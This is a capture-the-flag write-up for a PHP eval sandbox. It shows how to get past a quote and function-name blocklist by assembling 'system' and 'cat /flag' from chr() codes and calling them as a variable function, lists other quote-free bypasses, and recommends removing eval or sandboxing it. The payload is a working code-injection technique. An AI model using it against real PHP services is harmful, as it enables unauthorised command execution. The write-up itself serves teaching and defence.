# paperdesk scratchpad — solution

```
rectf26{ch4r_ch4r_ch4r_n0_qu0t3s_n33d3d}
```

## 1. What the filter removes

The jail rejects `'`, `"`, the backtick, and these names: `system`, `exec`,
`passthru`, `popen`, `proc_open`, `include`, `require`, `eval`, `assert`,
`create_function`, `call_user_func`, `flag`, `cat`, `readfile`,
`file_get_contents`, `scandir`, `glob`.

Banning quotes looks decisive: no string literals means no function names and
no paths. It is not decisive, because a PHP string is just bytes.

## 2. Build the strings from bytes

`chr()` converts an integer to a byte and `.` concatenates, so both the function
name and the command can be assembled without a single quote:

```php
$f = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109);      // "system"
$p = chr(99).chr(97).chr(116).chr(32).chr(47).chr(102)           // "cat /f"
   . chr(108).chr(97).chr(103);                                  // "lag"
$f($p);
```

`$f($p)` is a **variable function call**: a string in a variable is a callable.
That also disposes of the name blocklist — the literal `system` never appears
in what we send.

```
$ python3 solution/solve.py
[*] payload is 233 chars, built entirely from chr() codes
paperdesk scratchpad 0.9 (php 8.3.37)
One statement per line.
> rectf26{ch4r_ch4r_ch4r_n0_qu0t3s_n33d3d}
```

## 3. The same trick without chr()

If `chr()` were blocked too, the genre has more moves: build strings out of
existing ones (`array_keys($GLOBALS)` returns variable names as strings, giving
you most letters), use constants like `PHP_EOL` and `DIRECTORY_SEPARATOR`, or
use heredoc/nowdoc syntax, which needs no quotes at all. This is why "no quotes"
is a syntactic restriction rather than a semantic one.

## 4. What the correct fix is

The scratchpad should not `eval` at all. If it must evaluate, run it in a
sandbox that has no filesystem and no `system` available (a separate container
with a strict `open_basedir`, `disable_functions`, and no shell), because the
language will always be able to spell a string it is not supposed to spell.

## References

* PHP manual, `chr` and string operators — the mechanism used here:
  <https://www.php.net/manual/en/function.chr.php>
  and <https://www.php.net/manual/en/language.operators.string.php>
* PHP manual, *Variable functions*:
  <https://www.php.net/manual/en/functions.variable-functions.php>
* PHP manual, `eval` — including the warning that it is "very dangerous":
  <https://www.php.net/manual/en/function.eval.php>
* PHP manual, `disable_functions` and `open_basedir` (the structural mitigation):
  <https://www.php.net/manual/en/ini.core.php#ini.disable-functions>
* OWASP, *Code injection*:
  <https://owasp.org/www-community/attacks/Code_Injection>
* CWE-95, *Improper Neutralization of Directives in Dynamically Evaluated Code
  ('Eval Injection')*: <https://cwe.mitre.org/data/definitions/95.html>
